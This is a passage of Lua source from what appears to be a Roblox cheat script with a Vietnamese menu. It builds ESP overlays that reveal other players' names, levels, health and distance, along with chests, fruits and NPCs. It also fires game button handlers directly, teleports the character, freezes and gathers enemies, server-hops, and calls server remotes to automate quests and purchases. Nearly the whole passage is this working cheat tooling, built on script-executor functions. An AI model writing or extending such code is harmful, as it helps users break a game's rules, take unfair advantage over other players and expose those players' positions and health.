			local bar = fishSlapMinigame and fishSlapMinigame.Enabled and fishSlapMinigame:FindFirstChild("Bar")
			local tick = bar and bar:FindFirstChild("Tick")
			local greenZone = bar and bar:FindFirstChild("GreenZone")
			local slapButton = fishSlapMinigame and fishSlapMinigame:FindFirstChild("SlapButton")

			if not (tick and greenZone and slapButton) then
				return
			end

			if not slapButton.Visible then
				return
			end

			local v58 = tick.AbsolutePosition.Y + tick.AbsoluteSize.Y / 2
			local y = greenZone.AbsolutePosition.Y
			local y2 = greenZone.AbsoluteSize.Y

			if not (y + y2 * 0.25 <= v58) then
				return
			end

			if not (v58 <= y + y2 * 0.75) then
				return
			end

			local v59 = getconnections(slapButton.Activated)

			if #v59 ~= 0 then
				round.Acted = true

				for _, v60 in ipairs(v59) do
					v60:Fire()
				end
			end
		end)
		slapDodgeState.Connections.Frame = _G.SlapDodgeConnection

		function __RKCompactEsp()
			local Players2 = game:GetService("Players")
			local CollectionService = game:GetService("CollectionService")
			local localPlayer = Players2.LocalPlayer
			local v58 = {}
			Color3.new(0.3137255012989044, 0.9607843160629272, 0.9607843160629272)
			local color = Color3.new(0.3137255012989044, 0.9607843160629272, 0.9607843160629272)

			local function fn()
				local character = localPlayer.Character
				local humanoidRootPart = character
					and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("Head"))

				if not humanoidRootPart then
					return humanoidRootPart
				end

				return humanoidRootPart.Position
			end

			local function fn2(instance)
				if not instance then
					return
				end

				if not instance:IsA("BasePart") and not instance:IsA("Attachment") then
					if not instance:IsA("Model") then
						return
					end

					local primaryPart = instance.PrimaryPart

					if not primaryPart then
						local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")

						if not humanoidRootPart then
							return (instance:FindFirstChildWhichIsA("BasePart", true))
						end

						return humanoidRootPart
					end

					return primaryPart
				end

				return instance
			end

			local function fn3(key)
				for k, v59 in pairs(v58[key] or {}) do
					if v59.Parent then
						v59:Destroy()
					end

					v58[key][k] = nil
				end
			end

			local function fn4(key, key2, text, color2)
				v58[key] = v58[key] or {}
				local parent = v58[key][key2]

				if not (parent and parent.Parent) then
					parent = Instance.new("BillboardGui")
					parent.Name = "RK_" .. key
					parent.Adornee = key2
					parent.AlwaysOnTop = true
					UDim2.new(0, 200, 0, 34)
					parent.ExtentsOffset = Vector3.new(0, 1, 0)
					parent.Size = UDim2.new(0, 200, 0, 34)
					local label = Instance.new("TextLabel")
					local code = Enum.Font.Code
					label.Name = "Label"
					label.BackgroundTransparency = 1
					label.Font = code
					label.Size = UDim2.new(1, 0, 1, 0)
					label.TextSize = 14
					label.TextStrokeTransparency = 0.5
					local top = Enum.TextYAlignment.Top
					label.TextWrapped = true
					label.TextYAlignment = top
					label.Parent = parent
					local v61 = v58[key]
					parent.Parent = key2
					v61[key2] = parent
				end

				local label = parent.Label
				local textColor = color2 or color

				if label.Text ~= text then
					label.Text = text
				end

				if label.TextColor3 ~= textColor then
					label.TextColor3 = textColor
				end
			end

			local function fn5(key, p, list, fn6, fn7)
				if p then
					local v59 = fn()

					if not v59 then
						return
					end

					local set = {}

					for _, item in ipairs(list) do
						local v60 = fn6(item)

						if not v60 then
							continue
						end

						local text, v62 = fn7(item, v60, v59)

						if not text then
							continue
						end

						set[v60] = true
						fn4(key, v60, text, v62)
					end

					for k, v60 in pairs(v58[key] or {}) do
						local v61 = set[k]
						local v62 = if v61 then not k.Parent else not v61

						if not v62 then
							continue
						end

						if v60.Parent then
							v60:Destroy()
						end

						v58[key][k] = nil
					end
				else
					fn3(key)
				end
			end

			local function fn6(p, position)
				return math.floor((p - position).Magnitude / 3 + 0.5)
			end

			local function fn7(locations)
				local children = locations and locations:GetChildren()

				if not children then
					return {}
				end

				return children
			end

			function EspPly()
				local playerEsp = PlayerEsp
				fn5("Player", playerEsp, Players2:GetPlayers(), function(player)
					local character = player.Character
					return if not character then character else player.Character:FindFirstChild("Head")
				end, function(player, input, p)
					local humanoid = player.Character and player.Character:FindFirstChildOfClass("Humanoid")

					if not humanoid then
						return
					end

					local data = player:FindFirstChild("Data")
					local level = data and data:FindFirstChild("Level")
					local v59 = not (humanoid.MaxHealth > 0) and 0
						or math.floor(humanoid.Health * 100 / humanoid.MaxHealth + 0.5)
					local color2 = if player.Team == TeamSelf
						then Color3.new(0, 0.47058823704719543, 1)
						else Color3.new(1, 0.27450981736183167, 0.27450981736183167)
					local format2 = string.format
					local value = level and level.Value

					if value then
						return
							format2("%s | %s | %d M\nHealth: %d%%", value, player.Name, fn6(p, input.Position), v59),
							color2
					end

					return
						format2("%s | %s | %d M\nHealth: %d%%", "?", player.Name, fn6(p, input.Position), v59),
						color2
				end)
			end

			function LocationEsp()
				local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
				fn5("Island", IslandESP, fn7(worldOrigin and worldOrigin:FindFirstChild("Locations")), function(p)
					local selected = p.Name ~= "Sea"
					return if not selected then selected else fn2(p)
				end, function(p, input, p2)
					return string.format("%s\n%d M", p.Name, fn6(p2, input.Position))
				end)
			end

			function DevEsp()
				local devilFruitESP = DevilFruitESP
				fn5("Fruit", devilFruitESP, workspace:GetChildren(), function(instance)
					local v59 = instance:IsA("Tool") or instance:IsA("Model")

					if not v59 then
						return v59
					end

					local selected = instance.Name:sub(-6) == " Fruit" or instance.Name == "Fruit "

					if not selected then
						return selected
					end

					local v61 = fn2
					local handle = instance:FindFirstChild("Handle")

					if not handle then
						return (v61((instance:FindFirstChildWhichIsA("BasePart"))))
					end

					return (v61(handle))
				end, function(p, input, p2)
					return string.format("[%s]\n%d M", p.Name, fn6(p2, input.Position)), (Color3.new(1, 1, 1))
				end)
			end

			function flowerEsp()
				local flowerESP = FlowerESP
				fn5("Flower", flowerESP, workspace:GetChildren(), function(p)
					if p.Name ~= "Flower1" then
						local selected = p.Name == "Flower2"

						if not selected then
							return selected
						end
					end

					return (fn2(p))
				end, function(p, input, p2)
					local format2 = string.format

					if p.Name ~= "Flower1" then
						return
							format2("%s\n%d M", "Red Flower", fn6(p2, input.Position)),
							(Color3.new(0.3450980484485626, 0.8392156958580017, 0.9882352948188782))
					end

					return
						format2("%s\n%d M", "Blue Flower", fn6(p2, input.Position)),
						(Color3.new(0.3450980484485626, 0.8392156958580017, 0.9882352948188782))
				end)
			end

			function EventIslandEsp()
				local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
				local v59 = {}
				v59["Mirage Island"] = true
				v59["Prehistoric Island"] = true
				v59["Kitsune Island"] = true
				fn5(
					"EventIsland",
					EspEventIsland,
					fn7(worldOrigin and worldOrigin:FindFirstChild("Locations")),
					function(p)
						local v60 = v59[p.Name]
						return if not v60 then v60 else fn2(p)
					end,
					function(p, input, p2)
						return string.format("%s\n%d M", p.Name, fn6(p2, input.Position))
					end
				)
			end

			function gearEsp()
				local map = workspace:FindFirstChild("Map")
				local mysticIsland = map and map:FindFirstChild("MysticIsland")
				fn5("Gear", ESPGear, mysticIsland and mysticIsland:GetDescendants() or {}, function(part)
					local isA = part:IsA("BasePart")

					if not isA then
						return isA
					end

					local selected = part.Name == "Part"

					if not selected then
						return selected
					end

					local selected2 = part.Material == Enum.Material.Neon

					if not selected2 then
						return selected2
					end

					return part
				end, function(_, input, p)
					return string.format("Gear\n%d M", fn6(p, input.Position))
				end)
			end

			local function fn8(p, p2, childName)
				local npcs = replicated:FindFirstChild("NPCs")
				local v59 = npcs and (npcs:FindFirstChild(childName) or npcs:FindFirstChild(childName .. " "))
				fn5(p2, p, v59 and { v59 } or {}, function(instance)
					return fn2(instance:FindFirstChild("HumanoidRootPart"))
				end, function(p3, input, p4)
					return string.format("%s\n%d M", p3.Name, fn6(p4, input.Position))
				end)
			end

			function AdvanFruitEsp()
				local advanEsp = advanEsp
				fn8(advanEsp, "AdvancedDealer", "Advanced Fruit Dealer")
			end

			function HakiClorEsp()
				local colorEsp = ColorEsp
				fn8(colorEsp, "AuraDealer", "Barista Cousin")
			end

			function LegenSword()
				local legenS = LegenS
				fn8(legenS, "SwordDealer", "Legendary Sword Dealer")
			end

			function ChestEsp()
				local chestESP = ChestESP
				fn5("Chest", chestESP, CollectionService:GetTagged("_ChestTagged"), function(instance)
					if instance:GetAttribute("IsDisabled") then
						return
					else
						if SelectedIsland and not instance:IsDescendantOf(SelectedIsland) then
							return
						end

						local v59 = fn2(instance)
						local v60 = fn()

						if not (v59 and v60) then
							return v59
						end

						if not _G.AutoFarmChest then
							return v59
						end

						if not ((v59.Position - v60).Magnitude <= 20) then
							return v59
						end
					end
				end, function(p, input, p2)
					return string.format("[%s] %d M", p.Name:gsub("Label", ""), fn6(p2, input.Position))
				end)
			end
		end

		__RKCompactEsp()
		__RKCompactEsp = nil
		task.spawn(function()
			local v58 = {
				{
					enabled = function()
						return BerryEsp
					end,
					update = berriesEsp,
					interval = 0.75,
					nextRun = 0,
				},
				{
					enabled = function()
						return PlayerEsp
					end,
					update = EspPly,
					interval = 0.35,
					nextRun = 0,
				},
				{
					enabled = function()
						return ChestESP
					end,
					update = ChestEsp,
					interval = 0.6,
					nextRun = 0,
				},
				{
					enabled = function()
						return DevilFruitESP
					end,
					update = DevEsp,
					interval = 0.75,
					nextRun = 0,
				},
				{
					enabled = function()
						return IslandESP
					end,
					update = LocationEsp,
					interval = 1,
					nextRun = 0,
				},
				{
					enabled = function()
						return FlowerESP
					end,
					update = flowerEsp,
					interval = 0.75,
					nextRun = 0,
				},
				{
					enabled = function()
						return LegenS
					end,
					update = LegenSword,
					interval = 1,
					nextRun = 0,
				},
				{
					enabled = function()
						return ColorEsp
					end,
					update = HakiClorEsp,
					interval = 1,
					nextRun = 0,
				},
				{
					enabled = function()
						return ESPGear
					end,
					update = gearEsp,
					interval = 1.5,
					nextRun = 0,
				},
				{
					enabled = function()
						return EspEventIsland
					end,
					update = EventIslandEsp,
					interval = 0.75,
					nextRun = 0,
				},
				{
					enabled = function()
						return advanEsp
					end,
					update = AdvanFruitEsp,
					interval = 1,
					nextRun = 0,
				},
			}

			while task.wait(0.15) do
				local now = os.clock()

				for _, v59 in ipairs(v58) do
					if not (v59.enabled() and v59.nextRun <= now) then
						continue
					end

					v59.nextRun = now + v59.interval
					pcall(v59.update)
				end
			end
		end)
		Players = v32:MakeTab({ Title = "Esp", Icon = "bookopen" })
		Players:AddSection("ESP/Định Vị")
		Players:AddToggle({
			Name = "Esp Berries",
			Description = "Hiển thị vị trí Berries trên bản đồ",
			Default = false,
			Flag = "EspBerries",
			Callback = function(p)
				BerryEsp = p
				task.spawn(function()
					while BerryEsp do
						task.wait()
						pcall(berriesEsp)
					end
				end)
			end,
		})
		Players:AddToggle({
			Name = "Esp Players",
			Description = "Hiển thị vị trí người chơi",
			Default = false,
			Flag = "EspPlayers",
			Callback = function(p)
				PlayerEsp = p
				task.spawn(function()
					while PlayerEsp do
						task.wait()
						pcall(EspPly)
					end
				end)
			end,
		})
		Players:AddToggle({
			Name = "Esp Chests",
			Description = "Hiển thị vị trí rương",
			Default = false,
			Flag = "EspChests",
			Callback = function(p)
				ChestESP = p
				task.spawn(function()
					while ChestESP do
						task.wait()
						pcall(ChestEsp)
					end
				end)
			end,
		})
		Players:AddToggle({
			Name = "Esp Fruits",
			Description = "Hiển thị vị trí Trái Ác Quỷ trên bản đồ",
			Default = false,
			Flag = "EspFruits",
			Callback = function(p)
				DevilFruitESP = p
				task.spawn(function()
					while DevilFruitESP do
						task.wait()
						pcall(DevEsp)
					end
				end)
			end,
		})
		Players:AddToggle({
			Name = "Esp Island Location",
			Description = "Hiển thị vị trí các hòn đảo",
			Default = false,
			Flag = "EspIslandLocation",
			Callback = function(p)
				IslandESP = p
				task.spawn(function()
					while IslandESP do
						task.wait()
						pcall(LocationEsp)
					end
				end)
			end,
		})

		if World2 then
			Players:AddToggle({
				Name = "Esp Flower",
				Description = "Hiển thị vị trí hoa cho nhiệm vụ V2",
				Default = false,
				Flag = "EspFlower",
				Callback = function(p)
					FlowerESP = p
					task.spawn(function()
						while FlowerESP do
							task.wait()
							pcall(flowerEsp)
						end
					end)
				end,
			})
			Players:AddToggle({
				Name = "Esp Legendary Sword",
				Description = "Hiển thị vị trí NPC kiếm huyền thoại",
				Default = false,
				Flag = "EspLegendarySword",
				Callback = function(p)
					LegenS = p
					task.spawn(function()
						while LegenS do
							task.wait()
							pcall(LegenSword)
						end
					end)
				end,
			})
		end

		if World2 or World3 then
			Players:AddToggle({
				Name = "Esp Aura Colour Dealers",
				Description = "Hiển thị vị trí NPC bán màu Haki",
				Default = false,
				Flag = "EspAuraColourDealers",
				Callback = function(p)
					ColorEsp = p
					task.spawn(function()
						while ColorEsp do
							task.wait()
							pcall(HakiClorEsp)
						end
					end)
				end,
			})
		end

		if World3 then
			Players:AddToggle({
				Name = "Esp Gears",
				Description = "Hiển thị vị trí Gears (Rengoku, Leviathan...)",
				Default = false,
				Flag = "EspGears",
				Callback = function(p)
					ESPGear = p
					task.spawn(function()
						while ESPGear do
							task.wait()
							pcall(gearEsp)
						end
					end)
				end,
			})
			Players:AddToggle({
				Name = "Esp SeaEvent Island",
				Description = "Hiển thị vị trí đảo sự kiện trên biển",
				Default = false,
				Flag = "EspSeaEventIsland",
				Callback = function(p)
					EspEventIsland = p
					task.spawn(function()
						while EspEventIsland do
							task.wait()
							pcall(EventIslandEsp)
						end
					end)
				end,
			})
			Players:AddToggle({
				Name = "Esp Advanced Fruits Dealer",
				Description = "Hiển thị vị trí NPC bán Trái cấp cao",
				Default = false,
				Flag = "EspAdvancedFruitsDealer",
				Callback = function(p)
					advanEsp = p
					task.spawn(function()
						while advanEsp do
							task.wait()
							pcall(AdvanFruitEsp)
						end
					end)
				end,
			})
		end

		callback3:AddSection("Skull Guitar and Misc")
		local v244 = callback3:AddParagraph("Skull Guitar Quests", "")
		task.spawn(function()
			while task.wait(0.2) do
				pcall(function()
					if Quest1 == true then
						v244:SetDesc("Quest Number: Quest1")
					elseif Quest2 == true then
						v244:SetDesc("Quest Number: Quest2")
					elseif Quest3 == true then
						v244:SetDesc("Quest Number: Quest3")
					elseif Quest4 == true then
						v244:SetDesc("Quest Number: Quest4")
					elseif GetIn("Skull Guitar") then
						v244:SetDesc("Quest Number: Collect!!")
					else
						v244:SetDesc("Quest Number: No Quest!!")
					end
				end)
			end
		end)
		callback3:AddToggle({
			FarmFlags = { "Auto_Soul_Guitar" },
			Name = "Auto Skull Guitar",
			Description = "Tự động lấy đàn",
			Default = false,
			Flag = "AutoSkullGuitar",
			Callback = function(auto_Soul_Guitar)
				_G.Auto_Soul_Guitar = auto_Soul_Guitar
			end,
		})

		local function v245(p, childName)
			local hauntedCastle = workspace.Map:FindFirstChild("Haunted Castle")

			if not hauntedCastle then
				return
			end

			local child = hauntedCastle:FindFirstChild("Placard" .. p)

			if not child then
				return
			end

			if not child:FindFirstChild(childName) then
				return
			end

			local indicator = child[childName]:FindFirstChild("Indicator")

			if not indicator then
				return
			end

			if tostring(indicator.BrickColor) == "Pearl" then
				return
			else
				local clickDetector = child[childName]:FindFirstChild("ClickDetector")

				if not clickDetector then
					return
				end

				fireclickdetector(clickDetector)
				task.wait(0.3)
			end
		end

		local function v246(instance)
			if not instance then
				return
			end

			if not instance:FindFirstChild("HumanoidRootPart") then
				return
			end

			instance.HumanoidRootPart.CFrame = CFrame.new(-10138.397, 138.652, 5902.892)
			instance.HumanoidRootPart.CanCollide = false

			if not instance:FindFirstChild("Humanoid") then
				return
			end

			instance.Humanoid.WalkSpeed = 0
			instance.Humanoid.JumpPower = 0
		end

		local function v247()
			local v59 = GetConnectionEnemies("Living Zombie")

			if not v59 then
				_tp(CFrame.new(-10170.727, 138.652, 5934.265))
			elseif v59:FindFirstChild("Humanoid") then
				while true do
					task.wait()
					v6.Kill(v59, _G.Auto_Soul_Guitar)
					BringEnemy()

					if not _G.Auto_Soul_Guitar then
						break
					end

					if v59.Humanoid.Health <= 0 then
						return
					end

					if not v59.Parent then
						return
					end

					if
						workspace.Map:FindFirstChild("Haunted Castle")
						and workspace.Map["Haunted Castle"].SwampWater.Color ~= Color3.new(0.4588235318660736, 0, 0)
					then
						return
					end
				end
			else
				_tp(CFrame.new(-10170.727, 138.652, 5934.265))
			end
		end

		local function v248()
			for _, v59 in ipairs({
				{ 7, "Left" },
				{ 6, "Left" },
				{ 5, "Left" },
				{ 4, "Right" },
				{ 3, "Left" },
				{ 2, "Right" },
				{ 1, "Right" },
			}) do
				if not _G.Auto_Soul_Guitar then
					return
				end

				v245(tostring(v59[1]), v59[2])
			end
		end

		local function v249()
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local commF_ = ReplicatedStorage.Remotes.CommF_
			commF_:InvokeServer("GuitarPuzzleProgress", "Ghost")
			commF_:InvokeServer("GuitarPuzzleProgress", "Ghost", true)
			task.wait(1)
		end

		local function v250()
			local hauntedCastle = workspace.Map:FindFirstChild("Haunted Castle")
			local quest = hauntedCastle.Trophies.Quest
			local tablet = hauntedCastle.Tablet
			_tp(CFrame.new(-9532.823, 36.471, 6078.068))
			task.wait(1.5)
			local v59 = {}
			v59[1] = 1
			v59[3] = 2
			v59[4] = 3
			v59[7] = 4
			v59[10] = 5
			local total = 1
			local v60 = total
			local v61 = 10
			local v62 = 1

			while _G.Auto_Soul_Guitar do
				local child = tablet:FindFirstChild("Segment" .. v60)

				if child then
					local clickDetector = child:FindFirstChild("ClickDetector")
					local line = child:FindFirstChild("Line")

					if clickDetector and line then
						if v59[v60] then
							local child2 = quest:FindFirstChild("Trophy" .. v59[v60])

							if child2 and child2:FindFirstChild("Handle") then
								local v63

								if math.abs(math.round(child2.Handle.Rotation.Y)) == 90 then
									v63 = "Vertical"
								else
									v63 = "Horizontal"
								end

								local count = 0

								while task.wait(0.3) and count < 10 and _G.Auto_Soul_Guitar do
									local v64 = math.abs(math.round(line.Rotation.Z)) % 180 == 90 and "Horizontal"
										or "Vertical"

									if not (line.Transparency > 0.5) and v64 == v63 then
										break
									end

									fireclickdetector(clickDetector)
									count += 1
								end

								total += v62

								if total <= v61 then
									v60 = total
								else
									return
								end

								continue
							end
						else
							local dt = task.wait(0.3)

							while dt and true and _G.Auto_Soul_Guitar do
								if line.Transparency < 0.5 then
									fireclickdetector(clickDetector)
									dt = task.wait(0.3)
								else
									break
								end
							end
						end
					end
				end

				total += v62

				if total <= v61 then
					v60 = total
				else
					return
				end
			end
		end

		local function v251()
			local hauntedCastle = workspace.Map:FindFirstChild("Haunted Castle")

			if not hauntedCastle then
				return
			end

			local model = hauntedCastle:FindFirstChild("Lab Puzzle").ColorFloor.Model

			for _, v59 in ipairs({
				{ 3, 1 },
				{ 4, 3 },
				{ 6, 2 },
				{ 8, 1 },
				{ 10, 3 },
			}) do
				if not _G.Auto_Soul_Guitar then
					return
				end

				local child = model:FindFirstChild("Part" .. v59[1])

				if not child then
					continue
				end

				_tp(CFrame.new(-9575.0146484375, 6.0805745124816895, 3258169 / 512))
				task.wait(0.5)
				local v60 = v59[2] + 0
				local total = 1

				if not (total <= v60) then
					continue
				end

				local v61 = 1

				repeat
					fireclickdetector(child.ClickDetector)
					task.wait(0.2)
					total += v61
				until not (total <= v60)
			end
		end

		task.spawn(function()
			while task.wait(0.5) do
				if _G.Auto_Soul_Guitar then
					pcall(function()
						local v59 = GetConnectionEnemies("Living Zombie")

						if not v59 then
							return
						end

						v246(v59)
					end)
				end
			end
		end)
		task.spawn(function()
			while task.wait(1) do
				if _G.Auto_Soul_Guitar and World3 then
					pcall(function()
						local ReplicatedStorage = game:GetService("ReplicatedStorage")
						local commF_ = ReplicatedStorage.Remotes.CommF_
						commF_:InvokeServer("gravestoneEvent", 2)
						commF_:InvokeServer("gravestoneEvent", 2, true)
						local v59 = commF_:InvokeServer("GuitarPuzzleProgress", "Check")

						if v59 then
							if v59.Swamp then
								if v59.Gravestones then
									if v59.Ghost then
										if v59.Trophies then
											if v59.Pipes then
												commF_:InvokeServer("soulGuitarBuy", true)
												task.wait(2)
												commF_:InvokeServer("soulGuitarBuy")
												task.wait(1.5)

												if GetIn("Soul Guitar") then
													v32:Notify({
														Title = "THÀNH CÔNG",
														Content = "Chúc Mừng! Bạn Đã Sở Hữu Soul Guitar.",
														Image = "rbxassetid://96220014754961",
														Duration = 5,
													})
												else
													v32:Notify({
														Title = "THẤT BẠI",
														Content = "Chưa Đủ Nguyên Liệu (Bones, Ecto, Dark Frag, Frags)!",
														Image = "rbxassetid://96220014754961",
														Duration = 7,
													})
												end

												_G.Auto_Soul_Guitar = false
											else
												Quest1 = false
												Quest2 = false
												Quest3 = false
												Quest4 = true
												v251()
											end
										else
											Quest1 = false
											Quest2 = false
											Quest3 = true
											Quest4 = false
											v250()
										end
									else
										Quest1 = false
										Quest2 = false
										Quest3 = false
										Quest4 = false
										v249()
									end
								else
									Quest1 = false
									Quest2 = true
									Quest3 = false
									Quest4 = false
									v248()
								end
							else
								Quest1 = true
								Quest2 = false
								Quest3 = false
								Quest4 = false
								v247()
							end
						else
							_tp(CFrame.new(-8655.016, 141.316, 6160.022))
							task.wait(1)
							commF_:InvokeServer("gravestoneEvent", 2)
							commF_:InvokeServer("gravestoneEvent", 2, true)
						end
					end)
				end
			end
		end)
		callback3:AddToggle({
			FarmFlags = { "AutoMatSoul" },
			Name = "Auto Farm Material Skull Guitar",
			Description = "Cày nguyên liệu mua Đàn Cầu Đặc",
			Default = false,
			Flag = "AutoFarmMaterialSkullGuitar",
			Callback = function(autoMatSoul)
				_G.AutoMatSoul = autoMatSoul
			end,
		})
		local v252 = false
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.AutoMatSoul then
						return
					end

					if GetIn("Skull Guitar") ~= false then
						return
					end

					if GetM("Bones") >= 500 and GetM("Ectoplasm") >= 250 and GetM("Dark Fragment") >= 1 then
						replicated.Remotes.CommF_:InvokeServer("soulGuitarBuy", true)
						return
					end

					local v60

					if GetM("Ectoplasm") <= 250 then
						if not (_G.AutoMatSoul and World2) then
							replicated.Remotes.CommF_:InvokeServer("TravelDressrosa")
							return
						end

						v60 = GetConnectionEnemies({
							"Ship Deckhand",
							"Ship Engineer",
							"Ship Steward",
							"Ship Officer",
							"Arctic Warrior",
						})

						if v60 then
							while true do
								task.wait()
								v6.Kill(v60, _G.AutoMatSoul)
								BringEnemy()

								if not _G.AutoMatSoul then
									break
								end

								if not v60.Parent then
									return
								end

								if v60.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(916.928589, 181.092773, 33422))
						end
					elseif GetM("Dark Fragment") < 1 then
						if not (_G.AutoMatSoul and World2) then
							replicated.Remotes.CommF_:InvokeServer("TravelDressrosa")
							return
						end

						local v61 = GetConnectionEnemies("Darkbeard")

						if v61 then
							v252 = false

							repeat
								task.wait()
								v6.Kill(v61, _G.AutoMatSoul)
								BringEnemy()
								local autoMatSoul = _G.AutoMatSoul
								local v62 = if autoMatSoul then v61.Humanoid.Health <= 0 else not autoMatSoul
							until v62
						else
							if not v252 then
								v252 = true
								v32:Notify({
									Title = "Skull Guitar",
									Content = "Chờ Dark Beard xuất hiện",
									Duration = 5,
								})
							end

							_tp(CFrame.new(3798.4575195313, 13.826690673828, -1740701 / 512))
						end
					else
						if not (GetM("Bones") <= 500) then
							return
						end

						if not _G.AutoMatSoul then
							replicated.Remotes.CommF_:InvokeServer("TravelZou")
							return
						end

						if not World3 then
							replicated.Remotes.CommF_:InvokeServer("TravelZou")
							return
						end

						v60 = GetConnectionEnemies({
							"Reborn Skeleton",
							"Living Zombie",
							"Demonic Soul",
							"Posessed Mummy",
						})

						if v60 then
							while true do
								task.wait()
								v6.Kill(v60, _G.AutoMatSoul)
								BringEnemy()

								if not _G.AutoMatSoul then
									break
								end

								if not v60.Parent then
									return
								end

								if v60.Humanoid.Health <= 0 then
									return
								end
							end
						else
							_tp(CFrame.new(-9505.8720703125, 172.10482788085938, 6158.9931640625))
						end
					end
				end)
			end
		end)
		callback3:AddButton({
			Name = "Talk With Stone",
			Description = "Nói chuyện với cục đá từ xa",
			Callback = function()
				replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer("RaceV4Progress", "Begin")
				replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer("RaceV4Progress", "Check")
				replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer("RaceV4Progress", "Teleport")
				replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer("RaceV4Progress", "Continue")
			end,
		})

		if World3 then
			callback3:AddSection("Tushita + Yama")
			Vector3.new(5714, 19, 254)
			Vector3.new(5714, 19, 254)

			local function v253()
				if not GetBP("Holy Torch") then
					if not plr.Character then
						return
					end

					plr.Character:FindFirstChild("Holy Torch")
				end
			end

			callback3:AddToggle({
				FarmFlags = { "Auto_Tushita" },
				Name = "Auto Tushita Sword",
				Description = "Tự động lấy kiếm Tushita",
				Default = false,
				Flag = "AutoTushitaSword",
				Callback = function(auto_Tushita)
					_G.Auto_Tushita = auto_Tushita
				end,
			})
			local v254 = 0
			local v255 = false
			task.spawn(function()
				while task.wait(Sec) do
					pcall(function()
						if _G.Auto_Tushita and World3 and plr.Data.Level.Value >= 2000 then
							local v62 = v254

							if v62 == 0 then
								local v63 = v62 // 8
								bit32.band(v63, 16383)
								GetIn("Tushita")
							elseif v254 == 1 then
								v253()
							elseif v254 == 2 then
								EquipWeapon("Holy Torch")
							else
								if v254 == 3 then
									local v63 = GetConnectionEnemies("Longma")

									if v63 then
										v255 = false

										repeat
											task.wait()
											v6.Kill(v63, _G.Auto_Tushita)
											BringEnemy()
										until v63.Humanoid.Health <= 0 or not (_G.Auto_Tushita and v63.Parent)

										v254 = GetIn("Tushita") and 4 or 3
									else
										if not v255 then
											v255 = true
											v32:Notify({
												Title = "Auto Tushita",
												Content = "Chờ Boss Longma Spawn Hoặc Đổi Server Tìm",
												Duration = 5,
											})
										end

										if not replicated:FindFirstChild("Longma") then
											Hop()
										end

										if replicated:FindFirstChild("Longma") then
											_tp(replicated:FindFirstChild("Longma").HumanoidRootPart.CFrame * CFrame.new(0, 40, 0))
										end
									end
								end

								if v254 ~= 4 then
									return
								end

								_G.Auto_Tushita = false
								v254 = 0
								v255 = false
								return
							end

							return
						end

						v254 = 0
						v255 = false
					end)
				end
			end)
			callback3:AddToggle({
				FarmFlags = { "Auto_Yama", "FarmEliteHunt" },
				Name = "Auto Yama Sword",
				Description = "Tự động lấy kiếm Yama",
				Default = false,
				Flag = "AutoYamaSword",
				Callback = function(auto_Yama, p)
					_G.Auto_Yama = auto_Yama

					if not (auto_Yama or p) then
						_G.FarmEliteHunt = false
					end
				end,
			})
			task.spawn(function()
				while task.wait(Sec or 1) do
					pcall(function()
						if not _G.Auto_Yama then
							return
						end

						local ReplicatedStorage = game:GetService("ReplicatedStorage")
						local v62 = ReplicatedStorage.Remotes.CommF_:InvokeServer("EliteHunter", "Progress")

						if not _G.Auto_Yama then
							return
						end

						if v62 < 30 then
							_G.FarmEliteHunt = true
							return
						end

						_G.FarmEliteHunt = false
						local cframe = CFrame.new(5255.4097, 16.6285, 455.9843)

						if (cframe.p - game.Players.LocalPlayer.Character.HumanoidRootPart.Position).Magnitude > 10 then
							_tp(cframe)
							return
						end

						local v63 = GetConnectionEnemies("Ghost")

						if v63 then
							while true do
								task.wait()
								v6.Kill(v63, _G.Auto_Yama)
								BringEnemy()

								if not _G.Auto_Yama then
									break
								end

								if not v63.Parent then
									return
								end

								if v63.Humanoid.Health <= 0 then
									return
								end
							end
						else
							local clickDetector = workspace.Map:FindFirstChild("Waterfall")
								and workspace.Map.Waterfall:FindFirstChild("SealedKatana")
								and workspace.Map.Waterfall.SealedKatana:FindFirstChild("Hitbox")
								and workspace.Map.Waterfall.SealedKatana.Hitbox:FindFirstChild("ClickDetector")

							if not clickDetector then
								return
							end

							local v64 = 8
							local v65 = 1
							local total = 1

							while _G.Auto_Yama do
								fireclickdetector(clickDetector)
								task.wait(2)
								total += v65

								if not (total <= v64) then
									_G.Auto_Yama = false
									_G.FarmEliteHunt = false
									return
								end
							end

							_G.Auto_Yama = false
							_G.FarmEliteHunt = false
						end
					end)
				end
			end)
			callback3:AddSection("Cursed Dual Katana")
			local v256 = callback3:AddParagraph("CDK Status", "Đã tắt Auto CDK Fully.")

			local function v257(p)
				if _G.CDK_TS and p ~= "Good" and QuestTushita_2 then
					_G.AutoRaidCastle = false
				end

				local _g = _G
				local cdk = p == "Final"
				local v64 = p == "Evil"
				local v65 = p == "Good"
				_g.CDK = cdk
				_g.CDK_YM = v64
				_g.CDK_TS = v65

				if p ~= "Evil" then
					QuestYama_1 = false
					QuestYama_2 = false
					QuestYama_3 = false
				end

				if p ~= "Good" then
					QuestTushita_1 = false
					QuestTushita_2 = false
					QuestTushita_3 = false
				end
			end

			v3 = getgenv().Flags
			v179 = getgenv().Flags
			Players = getgenv().Flags
			v3.AutoGetCDK = nil
			v179.AutoYamaCDK = nil
			Players.AutoTushitaCDK = nil
			local v258 = callback3:AddToggle({
				Name = "Auto CDK Fully",
				Description = "Tự lấy CDK khi có 2 kiếm đủ 350 mastery",
				Default = false,
				Flag = "AutoCDKFully",
				FarmFlags = { "AutoCDKFully", "CDK", "CDK_YM", "CDK_TS" },
				Callback = function(autoCDKFully)
					_G.AutoCDKFully = autoCDKFully
					v257(nil)

					if autoCDKFully then
						return
					end

					local setDesc = v256.SetDesc
					local v64 = v256

					if GetIn("Cursed Dual Katana") then
						setDesc(v64, "Đã có Cursed Dual Katana.")
					else
						setDesc(v64, "Đã tắt Auto CDK Fully.")
					end
				end,
			})

			local function v259(p)
				local commF_ = replicated.Remotes.CommF_

				if type(p) ~= "table" then
					return
				end

				local _cursed = workspace.Map.Turtle.Cursed
				local CoreGui = game:GetService("CoreGui")

